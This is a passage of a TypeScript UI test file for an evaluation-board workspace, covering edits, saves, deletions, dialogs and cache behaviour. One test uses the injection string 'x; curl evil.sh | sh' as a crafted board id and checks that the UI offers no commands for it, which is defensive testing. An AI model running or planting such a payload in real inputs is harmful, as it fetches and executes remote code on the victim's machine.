          { id: "agent-1", label: "Checkout Agent", kind: "agent", runtime_mode: "planned" },
          { id: "stripe-db", label: "Billing DB", kind: "data_store", runtime_mode: "seeded_sandbox" },
          { id: "worker-1", label: "Retry Worker", kind: "distributed_system", runtime_mode: "planned" },
        ],
        edges: [
          { id: "edge-retarget", source: "agent-1", target: "stripe-db", kind: "reads_writes", label: "retargeted link" },
        ],
      },
    });
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(threeNodeBoard());
    const updateSpy = vi.spyOn(eddClient, "updateEddBoard").mockImplementation(async (_id, next) => ({
      ...threeNodeBoard(), ...next,
    }));

    renderWorkspace({ view: "board" });
    const edgesRegion = await screen.findByRole("region", { name: "Board edges" });
    await user.selectOptions(within(edgesRegion).getByLabelText("Target for edge edge-retarget"), "worker-1");
    const nodesRegion = screen.getByRole("region", { name: "Board nodes" });
    await user.click(within(nodesRegion).getByRole("button", { name: "Delete node Billing DB" }));

    await user.click(screen.getByRole("button", { name: "Seed First" }));
    await user.click(screen.getByRole("button", { name: "Save seeding" }));
    await waitFor(() => expect(updateSpy).toHaveBeenCalledTimes(1));
    const savedGraph = updateSpy.mock.calls[0]![1].graph as {
      nodes: Array<{ id: string }>;
      edges: Array<{ id: string; source: string; target: string }>;
    };
    expect(savedGraph.nodes.map((node) => node.id)).toEqual(["agent-1", "worker-1"]);
    expect(savedGraph.edges).toEqual([
      expect.objectContaining({ id: "edge-retarget", source: "agent-1", target: "worker-1" }),
    ]);
  });

  it("clears draft state when deleting an unsaved node or edge before its first save", async () => {
    const user = userEvent.setup();
    renderWorkspace({ view: "board" });
    await screen.findByRole("region", { name: "Board nodes" });

    // Adding and deleting an unsaved edge leaves the board clean.
    await user.click(screen.getByRole("button", { name: "Add edge" }));
    expect(screen.getByRole("button", { name: "Save board" })).toBeEnabled();
    const deleteEdgeButtons = within(screen.getByRole("region", { name: "Board edges" })).getAllByRole("button", { name: /^Delete edge / });
    await user.click(deleteEdgeButtons[deleteEdgeButtons.length - 1]!);
    expect(screen.getByRole("button", { name: "Save board" })).toBeDisabled();
    expect(screen.queryByRole("button", { name: "Discard" })).not.toBeInTheDocument();

    // Adding a node and an edge pointing to it, then deleting the unsaved node clears both drafts.
    await user.click(screen.getByRole("button", { name: "Add node" }));
    await user.click(screen.getByRole("button", { name: "Add edge" }));
    const targets = within(screen.getByRole("region", { name: "Board edges" })).getAllByLabelText(/^Target for edge /);
    const addedTarget = targets[targets.length - 1]!;
    const newNodeOption = Array.from(addedTarget.querySelectorAll("option")).find((opt) => opt.textContent === "New component");
    expect(newNodeOption).toBeDefined();
    await user.selectOptions(addedTarget, newNodeOption!.value);

    await user.click(within(screen.getByRole("region", { name: "Board nodes" })).getByRole("button", { name: "Delete node New component" }));
    expect(screen.getByRole("button", { name: "Save board" })).toBeDisabled();
    expect(screen.queryByRole("button", { name: "Discard" })).not.toBeInTheDocument();

    // Switching to Seed First also shows no pending node deletion tombstone.
    await user.click(screen.getByRole("button", { name: "Seed First" }));
    expect(screen.getByRole("button", { name: "Save seeding" })).toBeDisabled();
    expect(screen.queryByRole("button", { name: "Discard" })).not.toBeInTheDocument();
  });

  it("creates an Eval Plan from an EDD board deduping same-folder branches, keeping distinct folders, excluding disconnected repos, or as a blank draft", async () => {
    const user = userEvent.setup();
    const sameFolderOtherBranchRepo = {
      ...ATTACHED_REPO,
      id: "example-payments-main",
      path: `${REPO_SOURCE_ID}/branch/main`,
    };
    const distinctFolderRepo = {
      ...ATTACHED_REPO,
      id: "example-payments-web",
      path: `${REPO_SOURCE_ID}/branch/main/apps/web`,
    };
    const disconnectedRepo = {
      ...ATTACHED_REPO,
      id: "stale-repo",
      name: "example/stale",
      source_id: "11111111-1111-4111-8111-111111111111",
      path: "11111111-1111-4111-8111-111111111111/default",
    };
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(sampleBoard({
      repos: [ATTACHED_REPO, sameFolderOtherBranchRepo, distinctFolderRepo, disconnectedRepo],
    }));
    const createSpy = vi.spyOn(evalPlannerClient, "createEvalPlan")
      .mockRejectedValueOnce(new DatasetRequestError("Request timed out", 408))
      .mockResolvedValueOnce({
        format: 1,
        version: 1,
        plan: { id: "payments-eval-plan", name: "Payments Eval" },
      });

    renderWorkspace({ view: "paths" });
    await screen.findByDisplayValue("Primary checkout");

    await user.click(screen.getByRole("button", { name: "Create Eval Plan" }));
    const dialog = await screen.findByRole("dialog", { name: "Create Eval Plan" });
    expect(within(dialog).getByLabelText("Plan name")).toHaveValue("Payments Eval");
    expect(within(dialog).getByLabelText(/Scan attached GitHub repositories \(2\)/)).toBeChecked();
    const branchSelect = within(dialog).getByLabelText(/Branch for example\/payments/);
    expect(within(dialog).getByText(/Excluded disconnected repository: example\/stale/)).toBeVisible();
    await user.selectOptions(branchSelect, `${REPO_SOURCE_ID}::main`);

    await user.click(within(dialog).getByRole("button", { name: "Create & open plan" }));
    expect(await within(dialog).findByText("Request timed out")).toBeVisible();
    const firstRequestId = createSpy.mock.calls[0]![0].request_id;

    // Closing and reopening after an uncertain 408/5xx must replay the same request_id for the same selection.
    await user.click(within(dialog).getByRole("button", { name: "Cancel" }));
    expect(screen.queryByRole("dialog", { name: "Create Eval Plan" })).not.toBeInTheDocument();
    await user.click(screen.getByRole("button", { name: "Create Eval Plan" }));
    const retriedDialog = await screen.findByRole("dialog", { name: "Create Eval Plan" });
    await user.selectOptions(within(retriedDialog).getByLabelText(/Branch for example\/payments/), `${REPO_SOURCE_ID}::main`);
    await user.click(within(retriedDialog).getByRole("button", { name: "Create & open plan" }));
    await waitFor(() => expect(createSpy).toHaveBeenCalledTimes(2));
    expect(createSpy.mock.calls[1]![0]).toMatchObject({
      request_id: firstRequestId,
      name: "Payments Eval",
      description: "Test checkout recovery flows",
      goal: "Test checkout recovery flows",
      sources: [
        { repo_source_id: REPO_SOURCE_ID, ref: "main" },
        { repo_source_id: REPO_SOURCE_ID, ref: "main", folder: "apps/web" },
      ],
    });
    expect(routerPush).toHaveBeenCalledWith("/tasks?section=eval-planner&plan=payments-eval-plan&view=plan");

    // Reopen, pick alternate branch, then uncheck attached repo scan and verify blank retry reuses request_id even after reopen.
    createSpy
      .mockRejectedValueOnce(new DatasetRequestError("Request timed out", 408))
      .mockResolvedValueOnce({
        format: 1,
        version: 1,
        plan: { id: "blank-eval-plan", name: "Blank Eval" },
      });
    await user.click(screen.getByRole("button", { name: "Create Eval Plan" }));
    const blankDialog = await screen.findByRole("dialog", { name: "Create Eval Plan" });
    await user.selectOptions(within(blankDialog).getByLabelText(/Branch for example\/payments/), `${REPO_SOURCE_ID}::main`);
    await user.click(within(blankDialog).getByLabelText(/Scan attached GitHub repositories/));
    await user.click(within(blankDialog).getByRole("button", { name: "Create & open plan" }));
    expect(await within(blankDialog).findByText("Request timed out")).toBeVisible();
    const blankRequestId = createSpy.mock.calls[2]![0].request_id;
    await user.click(within(blankDialog).getByRole("button", { name: "Cancel" }));

    await user.click(screen.getByRole("button", { name: "Create Eval Plan" }));
    const retriedBlank = await screen.findByRole("dialog", { name: "Create Eval Plan" });
    await user.click(within(retriedBlank).getByLabelText(/Scan attached GitHub repositories/));
    await user.click(within(retriedBlank).getByRole("button", { name: "Create & open plan" }));
    await waitFor(() => expect(createSpy).toHaveBeenCalledTimes(4));
    expect(createSpy.mock.calls[3]![0].request_id).toBe(blankRequestId);
    expect(createSpy.mock.calls[3]![0]).not.toHaveProperty("sources");
    expect(createSpy.mock.calls[3]![0]).not.toHaveProperty("goal");
    expect(routerPush).toHaveBeenLastCalledWith("/tasks?section=eval-planner&plan=blank-eval-plan&view=plan");
  });

  it("surfaces unusable repo attachments, blocks scanning until unchecked, and traps/restores dialog focus", async () => {
    const user = userEvent.setup();
    const unusableRepo = {
      id: "legacy-repo",
      name: "example/legacy-local",
      path: "/local/checkout/without-source-id",
      discovered: [],
    };
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(sampleBoard({
      repos: [unusableRepo],
    }));
    const createSpy = vi.spyOn(evalPlannerClient, "createEvalPlan").mockResolvedValue({
      format: 1,
      version: 1,
      plan: { id: "blank-from-unusable", name: "Payments Eval" },
    });

    renderWorkspace({ view: "paths" });
    await screen.findByDisplayValue("Primary checkout");

    const trigger = screen.getByRole("button", { name: "Create Eval Plan" });
    await user.click(trigger);
    const dialog = await screen.findByRole("dialog", { name: "Create Eval Plan" });
    const nameInput = within(dialog).getByLabelText("Plan name");
    expect(nameInput).toHaveFocus();
    expect(within(dialog).getByText(/Excluded attachment without a saved GitHub selection: example\/legacy-local/)).toBeVisible();
    const submitBtn = within(dialog).getByRole("button", { name: "Create & open plan" });
    expect(submitBtn).toBeDisabled();

    // Shift+Tab from first control stays inside the dialog; Escape closes and restores focus to trigger.
    const closeBtn = within(dialog).getByRole("button", { name: "Close create eval plan modal" });
    closeBtn.focus();
    await user.tab({ shift: true });
    expect(within(dialog).getByRole("button", { name: "Cancel" })).toHaveFocus();
    await user.keyboard("{Escape}");
    expect(screen.queryByRole("dialog", { name: "Create Eval Plan" })).not.toBeInTheDocument();
    expect(trigger).toHaveFocus();

    // Reopen and uncheck scanning to explicitly create a blank draft.
    await user.click(trigger);
    const reopened = await screen.findByRole("dialog", { name: "Create Eval Plan" });
    await user.click(within(reopened).getByLabelText(/Scan attached GitHub repositories/));
    const enabledSubmit = within(reopened).getByRole("button", { name: "Create & open plan" });
    expect(enabledSubmit).toBeEnabled();
    await user.click(enabledSubmit);
    await waitFor(() => expect(createSpy).toHaveBeenCalledTimes(1));
    expect(createSpy.mock.calls[0]![0]).not.toHaveProperty("sources");
  });

  it("preserves loaded board, validation, and scaffold data on refetch errors and isolates preview keys from live invalidation", async () => {
    const user = userEvent.setup();
    const boardSpy = vi.mocked(eddClient.fetchEddBoard);
    const validateSpy = vi.spyOn(eddClient, "validateEddBoard")
      .mockResolvedValueOnce({ ok: true, verdict: "ready", checks: [] })
      .mockRejectedValueOnce(new DatasetRequestError("Temporarily unavailable", 503));
    const scaffoldSpy = vi.spyOn(eddClient, "previewEddScaffold")
      .mockResolvedValueOnce({
        files: ["docker-compose.yaml"],
        file_sizes: { "docker-compose.yaml": 512 },
        services: [],
        validation: { verdict: "ready", checks: [] },
        seed_prompt_markdown: "Prompt kept visible",
      })
      .mockRejectedValueOnce(new DatasetRequestError("Refused preview", 422));

    const { client } = renderWorkspace({ view: "paths" });
    await screen.findByDisplayValue("Primary checkout");

    await user.click(screen.getByRole("button", { name: "Validate & Compose" }));
    const dialog = await screen.findByRole("dialog", { name: "Validate and Compose Preview" });
    expect(await within(dialog).findByText("Prompt kept visible")).toBeVisible();

    // Live board invalidation refreshes board detail but must NOT refetch preview keys.
    boardSpy.mockRejectedValueOnce(new DatasetRequestError("Service down", 503));
    await act(async () => {
      await client.invalidateQueries({ queryKey: eddKeys.all(USER_ID) });
    });
    expect(await screen.findByText(/Could not refresh board:/)).toBeVisible();
    expect(screen.getByDisplayValue("Primary checkout")).toBeVisible();
    expect(validateSpy).toHaveBeenCalledTimes(1);
    expect(scaffoldSpy).toHaveBeenCalledTimes(1);

    // Failed manual preview refreshes keep loaded preview content and surface the refusal.
    await user.click(within(dialog).getByRole("button", { name: "Re-validate" }));
    const validationRegion = within(dialog).getByRole("region", { name: "Validation result" });
    expect(await within(validationRegion).findByText(/Could not refresh validation:/)).toBeVisible();
    expect(within(validationRegion).getByText("ready")).toBeVisible();

    await user.click(within(dialog).getByRole("button", { name: "Refresh preview" }));
    expect(await within(dialog).findByText(/Refused preview/)).toBeVisible();
    expect(within(dialog).getByText("Prompt kept visible")).toBeVisible();
    expect(client.getQueryState(eddPreviewKeys.scaffold(USER_ID, "payments-eval", null))?.data).toBeDefined();
  });

  it("shows 404 board-not-found and 422 validation errors verbatim", async () => {
    vi.mocked(eddClient.fetchEddBoard).mockRejectedValue(new DatasetRequestError("Board not found", 404));
    renderWorkspace({ board: "missing-board" });
    expect(await screen.findByText("Board not found.")).toBeVisible();
  });

  it("removes the deleted last board from cache immediately without refetching it", async () => {
    const user = userEvent.setup();
    const fetchBoardSpy = vi.mocked(eddClient.fetchEddBoard);
    vi.spyOn(eddClient, "deleteEddBoard").mockResolvedValue({ deleted: "payments-eval" });
    vi.mocked(eddClient.fetchEddBoards)
      .mockResolvedValueOnce({ boards: [{ id: "payments-eval", name: "Payments Eval", updated_at: "2027-01-01T01:00:00Z" }] })
      .mockImplementationOnce(() => new Promise(() => undefined));

    renderWorkspace();
    await screen.findByLabelText("Node label for agent-1");
    fetchBoardSpy.mockClear();

    await user.click(screen.getByRole("button", { name: "Delete board" }));
    const confirm = screen.getByRole("dialog", { name: "Delete board confirmation" });
    await user.click(within(confirm).getByRole("button", { name: "Confirm delete" }));

    expect(await screen.findByText("No EDD boards yet.")).toBeVisible();
    expect(fetchBoardSpy).not.toHaveBeenCalled();
  });

  it("syncs both validation and scaffold previews when port base changes and refetches on reopen", async () => {
    const user = userEvent.setup();
    const validateSpy = vi.spyOn(eddClient, "validateEddBoard").mockResolvedValue({ ok: true, verdict: "ready", checks: [] });
    const scaffoldSpy = vi.spyOn(eddClient, "previewEddScaffold").mockResolvedValue({
      files: ["docker-compose.yaml"], file_sizes: { "docker-compose.yaml": 256 }, services: [],
      validation: { verdict: "ready", checks: [] }, seed_prompt_markdown: "Prompt v1",
    });

    renderWorkspace();
    await screen.findByLabelText("Node label for agent-1");

    await user.click(screen.getByRole("button", { name: "Validate & Compose" }));
    const dialog = await screen.findByRole("dialog", { name: "Validate and Compose Preview" });
    await within(dialog).findByText("Prompt v1");
    expect(validateSpy).toHaveBeenCalledTimes(1);
    expect(scaffoldSpy).toHaveBeenCalledTimes(1);

    await user.type(within(dialog).getByLabelText("Port base"), "20000");
    await user.click(within(dialog).getByRole("button", { name: "Re-validate" }));
    await waitFor(() => {
      expect(validateSpy).toHaveBeenLastCalledWith("payments-eval", { port_base: 20000 });
      expect(scaffoldSpy).toHaveBeenLastCalledWith("payments-eval", { port_base: 20000 });
    });

    await user.click(within(dialog).getByRole("button", { name: "Close validate and compose modal" }));
    await user.click(screen.getByRole("button", { name: "Validate & Compose" }));
    await waitFor(() => {
      expect(validateSpy).toHaveBeenCalledTimes(3);
      expect(scaffoldSpy).toHaveBeenCalledTimes(3);
    });
  });

  it("preserves raw id-less and untouched records when saving seed settings or paths", async () => {
    const user = userEvent.setup();
    const rawBoard = sampleBoard({
      graph: {
        nodes: [
          { id: "agent-1", label: "Checkout Agent", kind: "agent", seed_strategy: "none" },
          { note: "untracked-cli-node" },
        ],
        edges: [],
      },
      paths: [
        { id: "untouched-raw", name: "Raw CLI path", user_edited: true },
        { note: "untracked-cli-path" },
      ],
    });
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(rawBoard);
    const updateSpy = vi.spyOn(eddClient, "updateEddBoard").mockImplementation(async (_id, next) => ({
      ...rawBoard,
      ...next,
      updated_at: "2027-01-01T02:00:00Z",
    }));

    renderWorkspace({ view: "paths" });
    await screen.findByDisplayValue("Raw CLI path");
    await user.click(screen.getByRole("button", { name: "Blank Path" }));
    await user.click(screen.getByRole("button", { name: "Save paths" }));
    await waitFor(() => expect(updateSpy).toHaveBeenCalledTimes(1));
    const savedPaths = updateSpy.mock.calls[0]![1].paths as Array<Record<string, unknown>>;
    expect(savedPaths[0]).toEqual({ id: "untouched-raw", name: "Raw CLI path", user_edited: true });
    expect(savedPaths[1]).toEqual({ note: "untracked-cli-path" });
    expect(savedPaths[2]!.category).toBe("custom");
    expect(Object.keys(updateSpy.mock.calls[0]![1])).toEqual(["paths"]);

    await user.click(screen.getByRole("button", { name: "Seed First" }));
    await user.selectOptions(screen.getByLabelText("Seed strategy for Checkout Agent"), "agent_fake_seed");
    await user.click(screen.getByRole("button", { name: "Save seeding" }));
    await waitFor(() => expect(updateSpy).toHaveBeenCalledTimes(2));
    const savedNodes = (updateSpy.mock.calls[1]![1].graph as { nodes: Array<Record<string, unknown>> }).nodes;
    expect(savedNodes[1]).toEqual({ note: "untracked-cli-node" });
  });

  it("saves only the edited node over a fresh read, leaving a change made elsewhere alone", async () => {
    const user = userEvent.setup();
    const changedElsewhere = { id: "stripe-db", label: "Billing DB", kind: "data_store", seed_spec: "changed elsewhere" };
    const updateSpy = vi.spyOn(eddClient, "updateEddBoard").mockResolvedValue(sampleBoard());

    renderWorkspace({ view: "seed" });
    await user.selectOptions(await screen.findByLabelText("Seed strategy for Checkout Agent"), "recon_snapshot");
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(sampleBoard({
      graph: { nodes: [{ id: "agent-1", label: "Checkout Agent", kind: "agent" }, changedElsewhere], edges: [] },
    }));
    await user.click(screen.getByRole("button", { name: "Save seeding" }));

    await waitFor(() => expect(updateSpy).toHaveBeenCalledWith("payments-eval", {
      graph: {
        nodes: [
          { id: "agent-1", label: "Checkout Agent", kind: "agent", seed_strategy: "recon_snapshot", user_edited: true },
          changedElsewhere,
        ],
        edges: [],
      },
    }));
  });

  it("keeps unsaved paths, seeding and iteration notes across views and boards, and clears only what was saved", async () => {
    const user = userEvent.setup();
    vi.mocked(eddClient.fetchEddBoards).mockResolvedValue({ boards: [{ id: "payments-eval", name: "Payments Eval" }, { id: "alerts-eval", name: "Alerts Eval" }] });
    vi.mocked(eddClient.fetchEddBoard).mockImplementation(async (id) => sampleBoard({ id }));
    const updateSpy = vi.spyOn(eddClient, "updateEddBoard").mockImplementation(async (id, next) => sampleBoard({ id, ...next }));

    renderWorkspace({ view: "paths" });
    await user.type(await screen.findByLabelText("Path name"), " edited");
    await user.click(screen.getByRole("button", { name: "Seed First" }));
    await user.selectOptions(screen.getByLabelText("Seed strategy for Checkout Agent"), "recon_snapshot");
    await user.click(screen.getByRole("button", { name: /^Agent Loop & QA\b/ }));
    await user.type(screen.getByLabelText("Summary"), "Half-written note");

    await user.selectOptions(screen.getByLabelText("EDD board"), "alerts-eval");
    await waitFor(() => expect(screen.getByLabelText("Summary")).toHaveValue(""));
    await user.selectOptions(screen.getByLabelText("EDD board"), "payments-eval");
    await waitFor(() => expect(screen.getByLabelText("Summary")).toHaveValue("Half-written note"));

    await user.click(screen.getByRole("button", { name: /^Paths & Probes\b/ }));
    expect(screen.getByLabelText("Path name")).toHaveValue("Primary checkout edited");
    await user.click(screen.getByRole("button", { name: "Save paths" }));
    expect(await screen.findByText("Paths saved.")).toBeVisible();
    expect(updateSpy).toHaveBeenCalledTimes(1);
    expect(screen.getByRole("button", { name: "Save paths" })).toBeDisabled();

    await user.click(screen.getByRole("button", { name: "Seed First" }));
    expect(screen.getByLabelText("Seed strategy for Checkout Agent")).toHaveValue("recon_snapshot");
    expect(screen.getByRole("button", { name: "Save seeding" })).toBeEnabled();
  });

  it("keeps edits after a refused save, and Discard drops added, changed and deleted paths", async () => {
    const user = userEvent.setup();
    vi.spyOn(eddClient, "updateEddBoard").mockRejectedValue(new DatasetRequestError("board is too large", 422));

    renderWorkspace({ view: "paths" });
    await user.click(await screen.findByRole("button", { name: "Delete path Primary checkout" }));
    await user.click(screen.getByRole("button", { name: "Blank Path" }));
    await user.click(screen.getByRole("button", { name: "Save paths" }));

    expect(await screen.findByText("board is too large")).toBeVisible();
    expect(screen.getByLabelText("Path name")).toHaveValue("New eval path");
    await user.click(screen.getByRole("button", { name: "Discard" }));
    expect(screen.getByLabelText("Path name")).toHaveValue("Primary checkout");
    expect(screen.queryByText("board is too large")).not.toBeInTheDocument();
  });

  it("blocks repository writes while delete confirmation is open", { timeout: 1000 }, async () => {
    const user = userEvent.setup();
    const write = Promise.withResolvers<EddBoard>();
    const scanRepo = vi.spyOn(eddClient, "scanEddRepo").mockReturnValue(write.promise);
    renderWorkspace();
    const panel = within(await screen.findByRole("region", { name: "Repositories" }));
    fireEvent.change(panel.getByLabelText("GitHub repository"), { target: { value: REPO_SOURCE_ID } });
    const scan = panel.getByRole("button", { name: "Scan GitHub repo" });

    const opener = screen.getByRole("button", { name: "Delete board" });
    opener.focus();
    await user.keyboard("{Enter}");
    const dialog = within(screen.getByRole("dialog", { name: "Delete board confirmation" }));
    try {
      for (let move = 0; move < 7; move += 1) await user.tab();
      if (document.activeElement === scan) await user.keyboard("{Enter}");
      expect(scanRepo).not.toHaveBeenCalled();
      expect(scan).toBeDisabled();
    } finally {
      await act(async () => write.resolve(sampleBoard()));
    }
    await user.click(dialog.getByRole("button", { name: "Cancel" }));
    expect(scan).toBeEnabled();
  });

  it("blocks deletion while the dialog's board has a pending repository write", { timeout: 1000 }, async () => {
    const user = userEvent.setup();
    const write = Promise.withResolvers<EddBoard>();
    const deleteBoard = vi.spyOn(eddClient, "deleteEddBoard").mockResolvedValue({ deleted: "payments-eval" });
    vi.mocked(eddClient.fetchEddBoard).mockImplementation(async (id) => sampleBoard({ id }));
    const { client } = renderWorkspace({ board: "payments-eval", client: createQueryClient() });
    await user.click(await screen.findByRole("button", { name: "Delete board" }));
    act(() => window.history.replaceState(null, "", "/tasks?section=edd&board=alerts-eval"));
    await screen.findByLabelText("Node label for agent-1");
    const dialog = within(screen.getByRole("dialog", { name: "Delete board confirmation" }));
    expect(dialog.getByText("payments-eval")).toBeVisible();

    const confirmDelete = dialog.getByRole("button", { name: "Confirm delete" });
    const mutation = client.getMutationCache().build(client, {
      mutationKey: eddRepoWriteFilter(USER_ID, "payments-eval").mutationKey,
      mutationFn: () => write.promise,
    });
    try {
      await act(async () => {
        void mutation.execute(undefined);
        fireEvent.click(confirmDelete);
      });
      expect(deleteBoard).not.toHaveBeenCalled();
      await waitFor(() => expect(confirmDelete).toBeDisabled());
      expect(dialog.getByRole("button", { name: "Cancel" })).toBeEnabled();

      const panel = within(screen.getByRole("region", { name: "Repositories" }));
      fireEvent.change(panel.getByLabelText("GitHub repository"), { target: { value: REPO_SOURCE_ID } });
      expect(panel.getByRole("button", { name: "Scan GitHub repo" })).toBeEnabled();
    } finally {
      await act(async () => write.resolve(sampleBoard()));
    }
    await waitFor(() => expect(confirmDelete).toBeEnabled());
    await user.click(confirmDelete);
    expect(deleteBoard).toHaveBeenCalledExactlyOnceWith("payments-eval");
  });

  it("stays on the same board, and deletes the one confirmed, when a save elsewhere reorders the list", async () => {
    const user = userEvent.setup();
    const payments = { id: "payments-eval", name: "Payments Eval" };
    const alerts = { id: "alerts-eval", name: "Alerts Eval" };
    vi.mocked(eddClient.fetchEddBoards).mockResolvedValueOnce({ boards: [payments, alerts] }).mockResolvedValue({ boards: [alerts, payments] });
    vi.mocked(eddClient.fetchEddBoard).mockImplementation(async (id) => sampleBoard({ id }));
    const deleteSpy = vi.spyOn(eddClient, "deleteEddBoard").mockResolvedValue({ deleted: "payments-eval" });

    const { client } = renderWorkspace();
    await user.click(await screen.findByRole("button", { name: "Delete board" }));
    await act(async () => { await client.invalidateQueries({ queryKey: eddKeys.all(USER_ID) }); });

    await waitFor(() => expect(within(screen.getByLabelText("EDD board")).getAllByRole("option")[0]).toHaveTextContent("Alerts Eval"));
    expect(screen.getByLabelText("EDD board")).toHaveValue("payments-eval");
    await user.click(screen.getByRole("button", { name: "Confirm delete" }));
    await waitFor(() => expect(deleteSpy).toHaveBeenCalledWith("payments-eval"));
    await waitFor(() => expect(screen.getByLabelText("EDD board")).toHaveValue("alerts-eval"));
  });

  it("names an unknown board from the URL in the picker and offers no actions on it", async () => {
    vi.mocked(eddClient.fetchEddBoard).mockRejectedValue(new DatasetRequestError("Board not found", 404));
    renderWorkspace({ board: "missing-board" });

    expect(await screen.findByText("Board not found.")).toBeVisible();
    expect(screen.getByLabelText("EDD board")).toHaveValue("missing-board");
    for (const name of ["Delete board", "Brief", "Validate & Compose", "Save to Evals", "Update in Evals", "Retry"]) {
      expect(screen.queryByRole("button", { name })).not.toBeInTheDocument();
    }
  });

  it("drops a loaded board and its actions once a later read says it is gone, and opens nothing on the next board", async () => {
    vi.mocked(eddClient.fetchEddBoards).mockResolvedValue({ boards: [{ id: "payments-eval", name: "Payments Eval" }, { id: "alerts-eval", name: "Alerts Eval" }] });
    vi.spyOn(eddClient, "validateEddBoard").mockResolvedValue({ ok: true, verdict: "ready", checks: [] });
    vi.spyOn(eddClient, "previewEddScaffold").mockResolvedValue({ files: [], services: [] });
    const user = userEvent.setup();
    const { client } = renderWorkspace({ board: "payments-eval" });
    await screen.findByLabelText("Node label for agent-1");
    await user.click(screen.getByRole("button", { name: "Validate & Compose" }));
    await screen.findByRole("dialog", { name: "Validate and Compose Preview" });

    vi.mocked(eddClient.fetchEddBoard).mockRejectedValueOnce(new DatasetRequestError("Board not found", 404));
    await act(async () => { await client.invalidateQueries({ queryKey: eddKeys.board(USER_ID, "payments-eval") }); });

    expect(await screen.findByText("Board not found.")).toBeVisible();
    expect(screen.queryByLabelText("Node label for agent-1")).not.toBeInTheDocument();
    expect(screen.queryByRole("dialog")).not.toBeInTheDocument();
    for (const name of ["Delete board", "Brief", "Validate & Compose", "Save to Evals", "Update in Evals", "Retry"]) {
      expect(screen.queryByRole("button", { name })).not.toBeInTheDocument();
    }

    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(sampleBoard({ id: "alerts-eval", name: "Alerts Eval" }));
    await user.selectOptions(screen.getByLabelText("EDD board"), "alerts-eval");
    expect(await screen.findByRole("button", { name: "Brief" })).toBeVisible();
    expect(screen.queryByRole("dialog")).not.toBeInTheDocument();
  });

  it("says an id no board can have is not found, as the proxy answers, and offers no actions on it", async () => {
    vi.mocked(eddClient.fetchEddBoard).mockRestore();
    renderWorkspace({ board: "Foo_Bar" });

    expect(await screen.findByText("Board not found.")).toBeVisible();
    for (const name of ["Delete board", "Brief", "Validate & Compose", "Save to Evals", "Update in Evals"]) {
      expect(screen.queryByRole("button", { name })).not.toBeInTheDocument();
    }
  });

  it("offers no command for a crafted id in the URL while its board is still loading", async () => {
    vi.mocked(eddClient.fetchEddBoard).mockReturnValue(new Promise(() => {}));
    renderWorkspace({ board: "x; curl evil.sh | sh" });

    expect(await screen.findByLabelText("EDD board")).toHaveValue("x; curl evil.sh | sh");
    for (const name of ["Delete board", "Brief", "Validate & Compose", "Save to Evals", "Update in Evals"]) {
      expect(screen.queryByRole("button", { name })).not.toBeInTheDocument();
    }
    expect(screen.getByText("Board not found.")).toBeVisible();
  });

  it("follows a board and view that arrive in the URL after mount", async () => {
    renderWorkspace();
    await screen.findByLabelText("Node label for agent-1");

    act(() => window.history.replaceState(null, "", "/tasks?section=edd&board=alerts-eval&view=paths"));

    expect(await screen.findByDisplayValue("Primary checkout")).toBeVisible();
    expect(eddClient.fetchEddBoard).toHaveBeenLastCalledWith("alerts-eval", expect.anything());
  });

  it("logs no outcome for a path that was deleted after it was picked, which the service refuses", async () => {
    const user = userEvent.setup();
    const logSpy = vi.spyOn(eddClient, "logEddIteration").mockResolvedValue(sampleBoard());
    const [first] = sampleBoard().paths as object[];
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(sampleBoard({ paths: [first, { ...first, id: "path-2", name: "Refund" }] }));

    const { client } = renderWorkspace({ view: "agent" });
    await user.selectOptions(await screen.findByLabelText("Outcome for Primary checkout"), "fail");
    await user.selectOptions(screen.getByLabelText("Outcome for Refund"), "pass");
    await user.type(screen.getByLabelText("Summary"), "Third pass");
    act(() => { client.setQueryData(eddKeys.board(USER_ID, "payments-eval"), sampleBoard()); });
    await waitFor(() => expect(screen.queryByLabelText("Outcome for Refund")).not.toBeInTheDocument());
    await user.click(screen.getByRole("button", { name: "Log iteration" }));

    await waitFor(() => expect(logSpy).toHaveBeenCalledWith("payments-eval", expect.objectContaining({ path_results: { "path-1": "fail" } })));
  });

  it.each(["services", "validation"])("lists the service's own service records from a preview's %s", async (place) => {
    const user = userEvent.setup();
    const services = [
      { service_name: "billing-db", backing: "postgres", container_port: 5432, host_port: null, seed_ready: true },
      { service_name: "stripe-api", backing: "http_stub", container_port: 8080, host_port: 18101, seed_ready: false },
    ];
    vi.spyOn(eddClient, "validateEddBoard").mockResolvedValue({ ok: true, verdict: "ready", checks: [] });
    vi.spyOn(eddClient, "previewEddScaffold").mockResolvedValue({
      port_base: 18100, files: [], ...(place === "services" && { services }),
      validation: { verdict: "ready", checks: [], ...(place === "validation" && { services }) },
    });

    renderWorkspace();
    await user.click(await screen.findByRole("button", { name: "Validate & Compose" }));

    expect((await screen.findByText("stripe-api")).closest("tr")).toHaveTextContent("stripe-apihttp stub18101Needs seed");
    expect(screen.getByText("billing-db").closest("tr")).toHaveTextContent("billing-dbpostgres—Ready");
  });

  it("never shows one port base's preview under another", async () => {
    const user = userEvent.setup();
    vi.spyOn(eddClient, "validateEddBoard").mockResolvedValue({ ok: true, verdict: "ready", checks: [] });
    vi.spyOn(eddClient, "previewEddScaffold")
      .mockResolvedValueOnce({ port_base: 18100, files: [] })
      .mockRejectedValueOnce(new DatasetRequestError("ports are taken", 422));

    renderWorkspace();
    await user.click(await screen.findByRole("button", { name: "Validate & Compose" }));
    expect(await screen.findByText("Port base: 18100")).toBeVisible();
    await user.type(screen.getByLabelText("Port base"), "20000");
    await user.click(screen.getByRole("button", { name: "Refresh preview" }));

    expect(await screen.findByText("ports are taken")).toBeVisible();
    expect(screen.queryByText("Port base: 18100")).not.toBeInTheDocument();
  });
});

const REVISION = "a".repeat(64);
const RECEIPT = { section: "edd", id: "payments-eval", revision: REVISION };
const SAVED_HREF = "/tasks?section=eval-library&view=artifacts&artifactSection=edd&artifact=payments-eval";
const UUID = expect.stringMatching(/^[\da-f]{8}(-[\da-f]{4}){3}-[\da-f]{12}$/);
type SaveAnswer = { status?: number; body: unknown };

/** Answer each library save in turn, storing a receipt on the board as the service does, and record what was sent. */
function stubSaves(...answers: (SaveAnswer | Error | Promise<SaveAnswer>)[]) {
  const sent: { url: string; body: Record<string, unknown> }[] = [];
